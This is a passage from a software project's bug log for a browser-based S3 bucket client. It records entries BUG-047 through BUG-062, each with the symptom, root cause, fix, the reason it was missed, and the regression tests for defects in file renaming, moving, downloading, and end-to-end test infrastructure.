is recorded in the run debrief (`docs/superpowers/plans/prefix-access-debrief-2026-09-16.md`). Logs under `.claude-scratch/prefix-access/`.

---

## BUG-062 — Renaming a file whose key has a non-Latin-1 character fails ("Headers constructor")

**Symptom.** Inline-renaming a file whose key contains a character above U+00FF (e.g.
`Anwar ｜ track.opus`, the full-width vertical bar `｜` = U+FF5C that yt-dlp substitutes for
the illegal `|`) failed immediately with `Headers constructor: Cannot convert value in
record<ByteString, ByteString> … value 65372 which is greater than 255`. The file was
un-renameable; the original was left untouched (the throw happens before any request is sent).

**Root cause.** Identical class to BUG-060, but at the inline **file-rename** site rather than
the move queue. A rename is a server-side copy (`CopyObject` + `DeleteObject`); `commitRename`
in `useRename.js` built its `CopySource` header by raw interpolation
(`` CopySource: `${bucket}/${oldKey}` ``). That header is a ByteString (Latin-1, ≤255), so the
browser's `Headers` constructor threw synchronously for any key with a character >255. BUG-060
fixed this class for MOVE (`move-key.js` `copySource`) but inline rename was a separate copy
site that never got the treatment — and a code comment in `useRename.js` explicitly flagged it
as a known follow-up left unaddressed during the hook extraction (v1.59.2).

**Fix.** Route the rename copy through the existing shared `copySource(bucket, key)` helper
(`move-key.js`), which percent-encodes each path segment (Latin-1 safe, `/`-preserving,
S3 URL-decodes back to the exact key). One-line change at the single copy site, plus removing
the stale follow-up comment. Scope: the one `CopySource` construction; the destination key
already rides in the URL path, which the SDK encodes correctly. Folder rename was never
affected — it dispatches to the move queue, which already used `copySource`.

**Why it wasn't caught earlier.** Same blind spot as BUG-060: every rename component test and
e2e spec used ASCII keys, which encode to themselves, so the raw interpolation looked correct.
The `Headers` ByteString check only fires in a real browser. The BUG-060 fix landed on the move
path only; the identical rename site was noted but deferred rather than fixed, and no test
exercised it with a >255 character.

**Test case.** Component: `test/components/browser-file-rename.test.jsx` — a case renaming a
key with U+FF5C asserts the `CopySource` passed to the mock is all-Latin-1
(`charCodeAt(0) <= 255`); RED→GREEN across this fix. Class guard: `test/source-invariants.test.js`
asserts no `src/` file constructs a `CopySource` from a string or template literal (covers the
whole BUG-060/062 class against a third recurrence). E2E (real browser, the only place the
throw occurs): `test/e2e/browser/file-rename.test.mjs` renames `Anwar ｜ track.opus` and asserts
the real bucket relocates the key. Matched-pair, all three engines, container image
`mcr.microsoft.com/playwright:v1.60.0-noble` (desktop): pre-fix RED for the right reason on
chromium/firefox/webkit (only this spec fails, bucket keeps `Anwar ｜ track.opus`), post-fix
all-green on all three. Device axis held at desktop deliberately — the bug is header-encoding,
device-invariant (click+type only). Logs: `.claude-scratch/e2e-prefix-*.log` (pre-fix),
`.claude-scratch/e2e-postfix-*.log` (post-fix).

## BUG-061 — A download job surfaces under a different account that shares its bucket name

**Symptom.** A download job created for one account's bucket (say `backups` on a B2 account)
would appear in the download panel — and could be resumed or verified — while connected to a
*different* account that also has a bucket named `backups`. The manifest is durable
(IndexedDB) and outlives the session that built it; reconnecting to a same-named bucket on
another account (or another provider) surfaced the wrong account's job as if it were the
current one. Reachable today via disconnect → reconnect; latent because it only bites when
two accounts reuse a common bucket name (`backups`, `media`, `assets` are common).

**Root cause.** Download jobs recorded `bucket` and `provider` but **not** `endpoint`, and
every match site compared on the bucket name alone: `listJobs` filtered
`j.bucket === credentials.bucket`, and `verify`/`handleDownloadStart`/`handleZipStart` each
guarded with `fresh.bucket !== credentials.bucket`. Move jobs already avoid exactly this
"credential confusion" by matching the **full origin** `{bucket, provider, endpoint}` (added
in a commit security review); download jobs never got the same treatment. Two accounts on
one provider with the same bucket name differ only by endpoint/key — invisible to a
bucket-name comparison.

**Fix.** A pure, legacy-tolerant `jobMatchesOrigin(job, {bucket, provider, endpoint})` in
`download-records.js` matches the full origin. `startJob` now records `endpoint`. All four
match sites route through the helper. Legacy tolerance: a job created before `endpoint` (or,
older, `provider`) was recorded has that field absent, and an absent field cannot exclude a
match — so old jobs fall back to bucket(+provider), preserving pre-fix behavior, while every
new job is disambiguated exactly. Additive; no IndexedDB version bump. Mirrors the move-jobs
origin-match precedent.

**Why it wasn't caught earlier.** Move jobs earned full-origin matching from a security
review; the download-job filter shipped earlier and was never revisited when the same class
applied. No test exercised two accounts sharing a bucket name — the download e2e uses a
single account/bucket. It surfaced in the multi-bucket redesign architecture review
(2026-09-04), which is exactly when multi-account access becomes common.

**Test case.** `download-records.test.js` → `jobMatchesOrigin`: rejects a same-bucket,
same-provider job from a different endpoint (two B2 accounts both with `backups`); accepts an
identical origin; rejects a different bucket or provider; legacy no-endpoint and no-provider
fallbacks covered. `source-invariants.test.js` asserts `handleDownloadStart` guards via
`jobMatchesOrigin` before presigning. No e2e coverage: harness cannot represent two accounts
with same-named buckets and IndexedDB jobs persisting across a reconnect.

## BUG-060 — Moving an object whose key has a non-Latin-1 character fails ("Headers constructor")

**Symptom.** Moving four objects (`Anwar al-Tafsir ｜ Week 1 [kPJPC9SbAjA].opus` and its
`.sha256`, `.webm`, `.webm.sha256` siblings) failed immediately, one error each:
`Headers constructor: Cannot convert value in record<ByteString, ByteString> … the
character at index 58 has value 65372 which is greater than 255`. Any object whose key
contains a character above U+00FF was un-moveable. The user assumed these were partially
transferred before closing the browser; in fact they had never moved at all.

**Root cause.** `65372 = U+FF5C "｜"`, the full-width vertical bar yt-dlp substitutes for the
illegal `|` in filenames. A move is a server-side copy, and the copy built its
`x-amz-copy-source` header from the raw key: `` CopySource: `${bucket}/${sourceKey}` ``
(`move-queue.js`, `move-multipart.js`). That header is a ByteString (Latin-1, ≤255), so the
browser's `Headers` constructor threw synchronously — before any request was sent — for any
key with a character >255. AWS's own docs state the copy-source value "must be URL-encoded";
Bucketer wasn't encoding it. The error proves the SDK passed the raw string through: the raw
"｜" reached the `Headers` constructor. Because the throw happened at request *construction*
(single `CopyObject` for these small files), nothing was sent to S3 — no orphaned uploads,
sources intact.

**Fix.** A shared `copySource(bucket, key)` helper in `move-key.js` percent-encodes each
path segment (`key.split('/').map(encodeURIComponent).join('/')`): non-ASCII becomes `%XX`
(Latin-1 safe), S3 URL-decodes it back to the exact key, and `/` is preserved as the key
separator. Both copy sites use it. Scope: the two `CopySource` constructions only — the
destination key already rides in the URL path, which the SDK encodes correctly.

**Why it wasn't caught earlier.** Every move test and e2e spec used ASCII keys, which encode
to themselves, so the raw interpolation looked correct. The failure only manifests in a real
browser (the `Headers` ByteString check), and no test moved an object with a >255 character.

**Test case.** Unit: `test/move-key.test.js` → `copySource` — the regression asserts
`[...result].every(c => c.charCodeAt(0) <= 255)` (the exact failure mode), plus `%EF%BD%9C`
encoding of U+FF5C and `/`-preservation. E2E (real browser, the only place the throw
occurs): `test/e2e/browser/move-unicode-key.test.mjs` moves `Anwar ｜ Wörk 日 [x].opus` into
a folder and asserts the real bucket relocates it. Matched-pair on chromium: FAILS on the
raw-interpolation code (move never relocates the key → timeout), PASSES after — verified
before commit; the full 3×3 container matrix runs it in CI.

## BUG-059 — Multipart copy aborted a whole large move on a single transient network blip

**Symptom.** Moving or renaming a very large object (above the 5 GiB single-request copy
cap, so copied via multipart `UploadPartCopy`) could fail outright when one part copy hit a
momentary network drop — a reset connection, a DNS/routing blip — even though retrying would
have succeeded. The larger the file, the longer each part held its connection open, so the
exposure grew exactly on the biggest, most expensive-to-restart moves (250 GB–1 TB+).

**Root cause.** `copyObjectMultipart` (`src/lib/move-multipart.js`) wrapped each
`UploadPartCopy` in `sendWithRetry`, whose retry predicate was `isThrottlingError` only
(503/429/SlowDown). Transient browser fetch failures surface as a `TypeError` ("Failed to
fetch" / "NetworkError…"), which that predicate does not match, so a single blip threw
straight out, the copy aborted the multipart upload, and the whole object failed. The upload
path already retried these (via `withUploadRetry` / `isRetryableUploadError`); the copy path
never adopted the broader predicate. Verified by a matched-pair unit test (below).

**Fix.** `sendWithRetry` gained an optional `retryOn` predicate (default unchanged:
`isThrottlingError`, so every existing caller behaves identically). The multipart copy path
passes `retryOn: isRetryableUploadError`, so an `UploadPartCopy` now retries transient
network errors as well as throttling. `UploadPartCopy` is idempotent per (uploadId,
partNumber), so a retry safely overwrites the same part. Scope: limited to the part-copy
call — the surrounding Create/Complete/Abort and the loose-file `CopyObject`/`DeleteObject`
in `move-queue.js` were left on throttle-only retry, as their exposure is far smaller.

**Why it wasn't caught earlier.** The copy path's retry was added for throttling (B2/Wasabi
SlowDown on large folder moves) and no test ever injected a transient network error into a
part copy; the gap was invisible to a green suite because throttling retry worked. It only
became material now that copy parts are large (1 GiB), which lengthens each connection and
raises the odds of a mid-part drop.

**Test case.** `test/move-multipart.test.js` — "retries a part copy that fails once with a
transient fetch error, then completes": the mock rejects part 2's first attempt with
`new TypeError('Failed to fetch')`, then succeeds; the test asserts part 2 is attempted
twice and the copy completes without aborting. Fails on pre-fix code (the `TypeError`
propagates and the multipart upload aborts), passes after.

## BUG-058 — Deep-linked #prefix= silently ignored on connect (dead isFirstMount path)

**Symptom.** Opening a share link carrying `#prefix=photos/2024/` and connecting landed
at the bucket root; the URL-specified folder was silently ignored. Found while building
the prefix-scoped-keys e2e specs (#60): the clamped-deep-link spec's notice never
rendered because the hash-restore path it rides on never executed.

**Root cause.** Browser restores the hash prefix only when `isFirstMount` is true, and
App computed `isFirstMount={browserKey === 0}` (v1.14.4). A later change made
`handleConnect` increment `browserKey` on every connect — including the first — so
Browser's first connected render always saw `browserKey === 1`. The restore branch
became unreachable; nothing failed loudly because starting at root is a valid state.

**Fix.** App tracks "first Browser mount of this page session" in a ref
(`firstBrowserMountRef`), retired by an effect after the first connected render.
Reconnects and permission-refresh remounts still start at root, exactly per the
v1.14.4 comment's intent ("only the very first mount restores the URL-specified path").

**Why it wasn't caught earlier.** No e2e ever asserted that a fresh page load with a
`#prefix=` hash lands in that folder after connect — existing specs asserted the hash
is *written* during navigation (BUG-029) and that form fields survive disconnect
(BUG-047), never the restore direction. A dead code path with a valid-looking fallback
is invisible to a green suite.

**Test case.** `test/e2e/browser/prefix-scope.test.mjs` — "an in-floor deep-link prefix
lands in that subfolder" (fails on pre-fix code: the row never renders because the app
lists the root/floor instead of the deep-linked folder), plus the clamp spec that
asserts the out-of-floor notice renders. Component-level:
`test/components/browser-base-prefix.test.jsx` "an initial hash prefix inside the floor
is honored" (drives Browser with `isFirstMount: true` directly).

## BUG-054 — A verified download job could become unreachable on every browser

**Symptom.** Caught before release, by the 2026-08-01 independent postmortem (finding F3;
also catalog defects 18/37), and reproduced live: verify a completed folder download whose
check finds missing files, reopen the panel — zero rows. No resume for the failures the
check itself marked retryable, no way to check again, and no Discard, so the manifest and
its FAILED items sat in IndexedDB permanently. On Firefox and Safari even a *clean* job
was unreachable, because the only row that could show it sat behind a Chromium-only
capability gate. A paused job with both failures and issued files also rendered as two
rows with two Discards.

**Root cause.** The panel's sections came from two independent filters
(status ≠ DONE ∧ remaining > 0; issued > 0 ∧ !verifiedAt) whose union was not total and
whose intersection was not empty. Verification stamped `verifiedAt` (excluding the job
from re-checking) and left `status` DONE (excluding it from resuming) — the promised
retry was structurally unreachable. The section carrying Discard was capability-gated.

**Fix.** One total classifier (`src/lib/download-lifecycle.js`): every persisted job maps
to exactly one of unfinished/sent/settled, every class renders a row, every row carries
Discard; capability gates may hide an action, never a row. A check that finds failures
demotes DONE → PAUSED so the classifier lists it as resumable; `verifiedAt` became purely
informational; verify results persist on the job (`lastVerify`) instead of dying with the
component; verification errors render (they were previously stored into state no branch
displayed — F4); end-of-run job writes go through a read-merge-write `updateJob` instead
of a stale whole-record snapshot (F6). Verification itself became streaming — key-ordered
item pages, per-name folder lookups, an O(1) `by_job_localname` index count for ambiguity
— honoring the module family's own bounded-memory rule (F7 / BUG-021).

**Why it wasn't caught earlier.** The feature's entire verification was a green unit and
component suite; the flow "verify finds problems → user retries them" was never traced
past its happy path, and no test asked "can the user still see this job afterwards?" The
reachability question only has meaning across the whole UI, which no per-list test asks.

**Test case.** `test/download-lifecycle.test.js` — the cross-product invariant (every
count combination classifies; the F3 shape classifies unfinished);
`test/e2e/browser/download-verify.test.mjs` — the full live flow: check finds problems →
job resumable on-screen → resume → re-check → settles → discardable; plus the unstubbed
"discardable without a picker" spec for the Firefox/Safari shape.

---

## BUG-055 — Archived files inflated every count the download promised

**Symptom.** Caught before release (postmortem F5, catalog 17/19). With 12 of 412 files
archived: the offer button said "Send 400 files (840 GB)" — the count for one set, the
size for another — and after a clean run the queue row read "Sent 400 of 412 — check your
downloads" forever, 12 files unaccounted with no explanation in sight.

**Root cause.** `appendManifestPage` accumulated every recorded item into
`counters.total`/`bytesTotal`, including SKIPPED (archived) rows that can never be
issued, and both UI surfaces read those counters.

**Fix.** The counters split: `total`/`bytesTotal` remain manifest truth;
`sendable`/`bytesSendable` (SKIPPED excluded) are what the offer quotes, and the task
total is the live PENDING count at run start — so a resume of 2 remaining files reads
"Sent 2 of 2", not "Sent 2 of 3". Legacy manifests self-heal on first listing. The
archived notice states both the count and the size set aside.

**Test case.** `test/download-manifest.test.js` — "archived items are counted in the
manifest totals but not the sendable counters"; component tests assert the offer button's
count and bytes describe the same set; `test/e2e/node/download-archived.test.mjs` runs
the pipeline against the real mock protocol (which now carries StorageClass). Browser-UI
e2e of archived flagging remains impossible honestly — the app derives the provider from
the endpoint, and a localhost mock can never detect as AWS; recorded here per the
harness-fidelity rule instead of implied by a green lane.

---

## BUG-056 — A user's own "(1)"-suffixed file could silence a missing-download verdict

**Symptom.** Caught before release (postmortem catalog defect 20). If the user's folder
contained their own, unrelated `report (1).pdf`, a genuinely missing `report.pdf` from
the job was reported "probably renamed by the browser" — exactly the reassurance that
sends nobody looking for a file that never arrived.

**Root cause.** The rename heuristic treated ANY collision-suffixed name as evidence for
its base name, keyed on the name alone.

**Fix.** A collision variant only counts as "probably ours, renamed" when its SIZE also
matches the expected file; a wrong-size variant is somebody else's file and the verdict
stays missing (and the item is marked FAILED, so a resume retries it).

**Test case.** `test/download-verify.test.js` — "a collision-suffixed file of the WRONG
size does not suppress a missing verdict" (and its right-size sibling).

---

## BUG-057 — A resumed ZIP download's progress label could read "N of M" with N > M

**Symptom.** Found in the final whole-branch review of the ZIP-download feature (not yet
released). Resume a ZIP job that already had some files staged from an earlier run — e.g.
5 DONE, 3 PENDING left — and the MasterQueue row read "Zipping 5 of 3…", then "Paused — 8
of 3 zipped": the "so far" count exceeding the "out of" total on the one row in the app
whose entire job is to report a count honestly (`docs/intent/master-queue.md`'s reason
downloads were excluded from the queue in the first place).

**Root cause.** `runZipJob`'s progress is deliberately cumulative — `completed` in
`src/lib/zip-job.js` starts at the prior run's DONE count and climbs through this run's
completions, because a ZIP is one file whose displayed progress must never regress across
a resume (confirmed by reading `onProgress`'s call sites in `zip-job.js` and the terminal
`doneCount = await countItemsByStatus(..., DONE)` read in `handleZipStart`, App.jsx —
both cumulative by design). But `total`, set once at task creation in `handleZipStart`
(`src/components/App.jsx`), was only `countItemsByStatus(..., PENDING)` — the per-run
remainder, not the cumulative scale `current` is measured on. On a fresh job DONE is 0, so
the two scales coincide and the bug is invisible; only a resume with prior DONE items
exposes the mismatch, because that specific case has no e2e coverage (the branch's e2e
resume arm's first run is not itself a resume — see the harness-fidelity note in this
entry's PR).

**Fix.** `handleZipStart` now sums `countItemsByStatus(..., DONE) +
countItemsByStatus(..., PENDING)` and uses that cumulative figure as both the task's
`fileCount` and `total`. A fresh run is unchanged (DONE is 0, so total still equals the
sendable count); a resume's total now covers everything sendable — prior and current — so
`current` can never exceed it.

**Why it wasn't caught earlier.** `test/components/master-queue-download.test.jsx`'s
running-zip-state test asserted only `/zipping/i` plus separate `body.includes('12')` /
`body.includes('412')` checks — loose enough to pass even with the two numbers
transposed, unrelated, or (as here) simply on different scales from each other. No test
modeled the specific resumed shape (`current` already past what a fresh run's `total`
could show).

**Test case.** `test/components/master-queue-download.test.jsx` — tightened the running-zip
test to the exact string `Zipping ${current} of ${total}…`, and added "REGRESSION: a
resumed zip label never shows current exceeding total (N ≤ M)": a task with
`current: 5, total: 8` (the post-fix cumulative shape) must render "Zipping 5 of 8…", and
must NOT render "Zipping 5 of 3…" (the pre-fix per-run-remainder shape).

---

## BUG-052 — The CSP silently blocked every folder download on an http endpoint

**Symptom.** Against any http endpoint — MinIO on a LAN is a first-class supported
configuration — a folder download issued nothing at all: no request left the browser, no
error appeared anywhere, and the app reported "Sent N of N". Present in the v1.43.0 branch
tag (never merged to `main` or deployed — production stayed v1.39.1). The same
block made the entire e2e environment (an http mock) inert: the download spec passed its
"page did not navigate" assertion precisely because the frame was forbidden from loading
anything, and zero downloads had ever occurred in e2e.

**Root cause.** v1.43.0 moved download issuance from an anchor to a hidden iframe
(BUG-050), and an iframe's navigation is governed by the bundle CSP's `frame-src` — which
was `https:` only. `connect-src` allowed `http:`, so probes and listings worked, masking
the block. The CSP was never considered in the iframe design; no design note mentions it.

**Fix.** `frame-src https: http:` in `src/index.html`, mirroring `connect-src` — no new
plaintext exposure, since credentials and object bytes already flow over http when the
user chooses an http endpoint. The e2e mock gained an https listener AND kept http, so
both transports are exercised.

**Why it wasn't caught earlier.** Three layers: the failure is silent by CSP design (a
blocked frame navigation reports nothing); the e2e harness was http-only, so the
environment that should have caught it was the one place the feature could never work;
and the spec asserted only an absence, which an inert feature satisfies. Found by the
2026-08-01 independent postmortem (finding F1), by demanding a presence observable.

**Test case.** `test/e2e/browser/download-completion.test.mjs` — "every issued file
becomes a download over plain http". Matched pair: pre-fix, 0 of 8 downloads (run
recorded 2026-08-01); post-fix, 8 of 8, http and https arms, with the mock's request log
confirming the attachment GETs server-side.

---

## BUG-053 — Reassigning the shared download iframe cancelled still-pending downloads

**Symptom.** In a folder download, files whose first response byte took longer than the
250 ms issue pacing silently never downloaded, while the app counted them ISSUED and
reported "Sent N of N". At 400 ms latency, a 40-file job delivered exactly 20 files — on
Chromium and Firefox alike. Only files issued immediately after a sampled probe (which
paced the loop by a full round trip) survived. Present in the v1.43.0 branch tag (never
merged to `main` or deployed — production stayed v1.39.1).

**Root cause.** All downloads shared one hidden iframe; assigning `src` REPLACES the
frame's in-flight navigation, and a navigation only becomes a download once response
headers arrive. Probe sampling (~20 per job) meant most issues were paced only by the
250 ms delay, so at any realistic TTFB the next assignment landed first and cancelled the
pending download. The fix was verified against the defect it targeted (navigation, from
BUG-050) and never against the behaviour it had to preserve (downloading).

**Fix.** Two independent layers: every file is now probed before issue (the probe's
awaited round trip guarantees at least one full RTT of pacing per file — the mechanism
that measurably protected files in the postmortem experiments), and issuance uses a
bounded pool of per-file iframes (`MAX_DOWNLOAD_FRAMES = 8`, oldest recycled) so
consecutive issues never share a frame. Probe semantics also became per-file: a failed
probe fails that file honestly instead of issuing a download that cannot succeed, and
only a streak of 3 consecutive denials blocks the job — one denial can be one deleted
object, because AWS returns 403 for a missing key when the caller lacks `s3:ListBucket`
(documented; real-provider measurement still pending — see
`docs/manual-checks/preflight-real-providers.md`).

**Why it wasn't caught earlier.** No test asserted a download ever completes — the e2e
proved the page didn't navigate, nothing more (and BUG-052 made downloads impossible in
e2e anyway). Manual verification ("10 downloads, 1 iframe") ran at localhost latency,
where responses always beat the pacing. Found by the independent postmortem (finding F2)
via matched-pair latency experiments.

**Test case.** `test/e2e/browser/download-completion.test.mjs` — "no file is lost when
the response is slower than the issue pacing": 40 files at 400 ms mock latency must
produce 40 download events. Matched pair: pre-fix 20 of 40 (run recorded 2026-08-01,
identical loss list to the postmortem experiment); post-fix 40 of 40, with a 0 ms control
arm proving the measurement.

---

## BUG-051 — Chromium segfaulted at launch in the e2e container, killing a random lane

**Symptom.** Roughly two full containerized e2e matrix runs in three (9 of 14 measured)
lost one lane: the browser process died with signal 11 at launch, before any page loaded.
Each failure claimed a different test as its victim — six failures produced six different
victims across unrelated specs — and the lane's own summary still printed "fail 0",
because the crash killed a suite-level setup hook, so subtests were reported cancelled
rather than failed.

**Root cause.** A race in glibc 2.35 (the Playwright `jammy` image's C library): reading
an environment variable is not safe against another thread writing one. `setenv`
reallocates the environ array; a concurrent `getenv` walking it can dereference freed
memory. Chromium is heavily multithreaded from early startup, which is when it fires.
Evidence: the fault address resolves inside `getenv` (173 bytes into the 229-byte
symbol); two crashes in different address-space layouts share identical low 12 bits of
the instruction pointer (same instruction, not scattered corruption); trap 13 with a
register value outside valid address space. glibc 2.39 (the `noble` image) includes the
upstream work making the read safe in these cases. Externally caused — nothing in this
project's code — recorded here per the BUG-025 precedent for external causes. Full
analysis: GitLab #54.

**Fix.** Container base switched jammy → noble in lockstep: `.gitlab-ci.yml` image,
`scripts/e2e-container.mjs`, `test/e2e/matrix-helpers.mjs` (`imageTagFromLock`), and its
unit test. Same Playwright version, same browser builds; one variable changed.

**Why it wasn't caught earlier.** Three compounding masks: the crash predated the session
that noticed it, and no baseline run existed to attribute it; the "fail 0" summary line
actively misreported a failed lane; and the failure was treated as a boolean
(`grep -c "Received signal 11"`) for several rounds of experiments instead of reading the
crash dump that contained the whole answer from its first occurrence.

**Test case.** `test/e2e-matrix-helpers.test.js` — "derives the pinned noble image from
the locked playwright version" pins the base and its comment records why it is
load-bearing. Evidence standard: 16 of 16 clean full-matrix runs post-switch against the
64% pre-switch failure rate (matched environment, one variable).

---

## BUG-050 — A failing download navigated the whole application away

**Symptom.** Caught before release, during browser verification of the folder-download
queue. A queued download whose presigned URL returned an error — a 403 from an
expired credential, a 404 from a key deleted between enumeration and issue — replaced
the running application with the bucket's error XML. The job died with it: the queue,
its progress, and the in-memory task state all went with the unmounted app. Reproduced
in Chromium, Firefox and WebKit.

**Root cause.** `issueBrowserDownload` created an `<a>` in the top-level document and
clicked it. A download only stays a download while the response carries
`Content-Disposition: attachment`. An error response does not — it is a small XML body
the browser is entitled to render — so the click stopped being a download and became a
navigation of the frame the anchor lived in, which was the application's own document.

The `download` attribute could not have prevented it: presigned S3 URLs are
cross-origin, and MDN is explicit that `download` "only works for same-origin URLs, or
the `blob:` and `data:` schemes".

**Fix.** `src/lib/download-issue.js` now loads the URL in one hidden, reused iframe
instead. A real download is still taken over by the download manager; an error renders
into a frame nobody sees. The frame is found by id rather than held in a module
variable, so a wiped DOM re-creates it instead of issuing into a detached node, and one
frame is reused because a job can be thousands of files. No `sandbox` attribute: it
blocks downloads outright without `allow-downloads`, and the configuration proven in
all three engines was a plain hidden frame (see BUG-038 for the local precedent of a
sandbox value breaking one engine).

**Why it wasn't caught earlier.** Nothing in the suite can navigate. Unit and component
tests run under jsdom, which does not implement navigation — it prints "Not implemented:
navigation to another Document" and continues, so the anchor's own behaviour was
invisible. The existing download e2e asserted that a correctly signed request went out
and returned the right bytes, which it did; the defect was entirely in what the browser
then did with a response that was *not* a success. It needed a real engine, the built
bundle, and an error status at the same time.

**Test case.** `test/e2e/browser/download-navigation.test.mjs` — "an error response
renders into the hidden frame, not the top frame": serves a 404 for `GetObject`, runs a
folder download, and asserts `page.url()` is unchanged, `#app` is still mounted, and
exactly one frame exists.

Proven by a matched pair on identical lanes, one variable changed — the pre-fix
`download-issue.js` restored from HEAD, then the fix put back:

| | pre-fix | post-fix |
|---|---|---|
| chromium / firefox / webkit × desktop | 0 of 3 lanes pass | 3 of 3 pass |
| `navigated to "…/dl/a.txt?X-Amz-…"` in the log | 3 (one per lane) | 0 |

Every engine ran in `mcr.microsoft.com/playwright:v1.60.0-jammy` (playwright 1.60.0;
chromium 148.0.7778.96, firefox 150.0.2, webkit 26.4). Uniform containerised execution
is deliberate and is the project's recorded methodology — see
`docs/review-download-parity/README.md`: "All three engines run in one container so no
engine is special-cased." Mixed native/containerised execution is listed in that
report's errata as a superseded method; a result obtained that way is not comparable
across engines.

The full 3×3 matrix (3 engines × desktop/Pixel 5/iPhone 13) is green with this spec
included: 42 tests per browser lane, 0 failed, 0 skipped.

`test/components/download-issue.test.jsx` covers frame reuse and re-creation under
jsdom, and is explicitly documented as *not* proof of the fix — jsdom cannot navigate.

---

## BUG-049 — Downloaded files were saved with percent-encoded names

**Symptom.** Downloading a file called `my file.jpg` saved it to disk as
`my%20file.jpg`. Any name containing a space, an accent, or most punctuation was
mangled the same way — `café.txt` became `caf%C3%A9.txt`. Live in production on
every download path: the per-row download in `Browser.jsx`, the duplicate-finder
row action in `DuplicatesModal.jsx`, and (newly) the Stage 2 download queue.

**Root cause.** All three call sites built the header as
`` `attachment; filename="${encodeURIComponent(name)}"` ``. `encodeURIComponent`
is for URL components; inside an HTTP quoted-string parameter nothing decodes it,
so the browser faithfully saved the literal percent-encoded text.

The reason this mattered at all is subtler than it looks. MDN states the
`download` attribute "only works for same-origin URLs, or the `blob:` and `data:`
schemes" — and presigned S3 URLs are cross-origin. So `a.download = leafName(key)`
was inert in **every** engine, and `Content-Disposition` was the only thing naming
the file. (This also corrects BUG-041, which recorded the ignored `download`
attribute as a WebKit quirk; it is spec-conformant behaviour everywhere.)

**Fix.** One tested helper, `contentDispositionAttachment()` in
`src/lib/presign-params.js`, emitting the two parameters RFC 6266 asks for: an
ASCII-only `filename="…"` fallback with `"` and `\` neutralised, plus
`filename*=UTF-8''…` carrying the real name percent-encoded per RFC 5987 —
including `*`, `'`, `(` and `)`, which `encodeURIComponent` leaves alone but
`attr-char` forbids. CR/LF are stripped so a key can never inject a second header.
All three call sites now presign through `presignDownloadParams()`.

**Why it wasn't caught earlier.** Nothing ever inspected the emitted header. The
existing download e2e spec asserts the *request* — that a correctly signed GET
goes out and returns the right bytes — which it did. The defect lived entirely in
a response header nobody read, and the saved filename is invisible to a test that
never touches the filesystem.

**Test case.** `test/presign-params.test.js` → the
`contentDispositionAttachment` suite: a space stays a space in the fallback and
becomes `%20` only in the ext-value; non-ASCII gets an ASCII fallback; `*'()` are
encoded; a `"` cannot terminate the parameter; CR/LF cannot inject a header. Plus
`test/source-invariants.test.js` → "download call sites use the shared presign
helper", which fails if any call site hand-rolls an attachment disposition again.

---

## BUG-048 — A regex written with raw control bytes blanked the whole app in the bundle

**Symptom.** Caught before release, during browser verification of the download
worklist. Every unit and component test passed (1,206 + 436), the build reported
success, and `dist/index.html` was produced — but loading it rendered nothing at
all. The console showed a single error at module load:
`Invalid regular expression: /[�-\u001F]/g: Range out of order in character
class`.

**Root cause.** `src/lib/download-naming.js` strips control characters from S3
keys before they become filenames. The character class was written with *literal*
control bytes rather than escape sequences — the file genuinely contained a NUL
byte, `0x1F`, and `0x7F` — because they are invisible in an editor and I did not
notice writing them.

Node read that source directly and formed a perfectly valid range, which is why
the whole test suite passed. esbuild, bundling the same file, could not carry a
raw NUL through its output and emitted U+FFFD in its place. The class became
`[�-\u001F]`, an inverted range, which throws at parse time. Because it is a
module-level `const`, the throw happened during module evaluation, so the entire
app failed to mount — a blank page, not a degraded feature.

**Fix.** One line in `src/lib/download-naming.js`: write the class as
`/[\u0000-\u001F\u007F]/g`. The behaviour is identical; only the source encoding
changes. The same literal bytes were also removed from
`test/download-naming.test.js`.

**Why it wasn't caught earlier.** The failure lives exactly in the gap between the
two things the test suite checks. Unit tests import source through Node, which
handles the raw bytes fine. Build tests assert on structure and version metadata,
not on whether the bundle *evaluates*. Nothing executed the bundled JavaScript, so
a bug that only exists after bundling was invisible to every automated check. It
surfaced only when the real `dist/index.html` was loaded in a real browser.

**Test case.** `test/source-invariants.test.js` → "no source file contains raw
control characters": walks `src/` and fails on any byte below `0x20` (other than
newline and tab) or `0x7F`. This is the cheap, general guard — it catches the
whole class rather than this one regex, and raw control bytes have no legitimate
place in this codebase's source anyway.

**Recurrence, in this entry itself (2026-07-31).** Control bytes above are now
written as backslash-`u` escape sequences. They were originally *literal* bytes
— this entry documented the mistake by committing it, and the "Fix" line quoted
the corrected regex using the very bytes the fix replaced, so it misrepresented
the one-line change it was describing.

The consequence was not cosmetic. A NUL makes `file` report BUG-LOG.md as
`data`, and any search that skips binary files then reports **no match, exit
code 1** — indistinguishable from a genuine absence — for strings this file
plainly contains. Verified: `/usr/bin/grep -c BUG-048 BUG-LOG.md` printed `1`
while a `-I`-passing ugrep printed nothing and exited 1. This log was therefore
unsearchable by any such tool for as long as those bytes were present, which
matters because CLAUDE.md directs readers to consult it *first* when writing
tests. The guard above did not catch it: it walks `src/` and only matches
`.js`/`.jsx`/`.css`, so Markdown was never in scope.

---

## BUG-047 — A share link does nothing when Bucketer is already open

**Symptom.** Reported in production. Opening a connection share link
(`#endpoint=…&bucket=…&keyId=…`) in a tab that already had Bucketer loaded left
the connect form completely empty, while the banner above it claimed "Endpoint
and bucket pre-filled from URL". Pressing Enter on the URL again did not help.
Only a hard reload worked.

**Root cause.** A URL differing only in its fragment — or identical to the
current one — is a *same-document navigation*. The browser does not reload, so
`readUrlParams()`, which `App.jsx` calls once in the `credentials` initializer
and once for `urlHadKeyId`, never ran again. Nothing anywhere listened for
`hashchange`; `Browser.jsx` listened for `popstate` but only to read the `prefix`
param for folder navigation.

This is sharper for Bucketer than for most apps: every deep-link parameter lives
in the fragment deliberately, so it never reaches a server (REQ-5). The
consequence is that *every* share link opened in an already-loaded tab is a
same-document navigation — the failure is the normal case, not an edge case.

The contradictory display came from the same hash being read at two different
times: `hasUrlParams()` runs on every render and saw the params, so the banner
appeared; `urlHadKeyId` and the form values were fixed at mount, when the hash
was different. The reporter's variant reached it via disconnect — the URL still
held the link, but `handleDisconnect` blanked the form, and re-entering that URL
could not restore it.

**Fix.** Two changes in `src/components/App.jsx`, both scoped to the
non-connected states:

1. A `hashchange` listener re-applies URL connection params, refreshes
   `urlHadKeyId`, and bumps `formResetKey` so `CredentialForm` — which reads
   `initial` only at mount — actually remounts. It ignores a hash carrying no
   connection params, so folder navigation's `#prefix=` rewrites are inert.
2. `handleDisconnect` merges `readUrlParams()` over the values it restores rather
   than blanking them, and forces the same remount only when the URL supplied
   something, leaving the ordinary disconnect path unchanged.

Scoped to disconnected/failed on purpose: `pushPrefixHistory()` only runs while
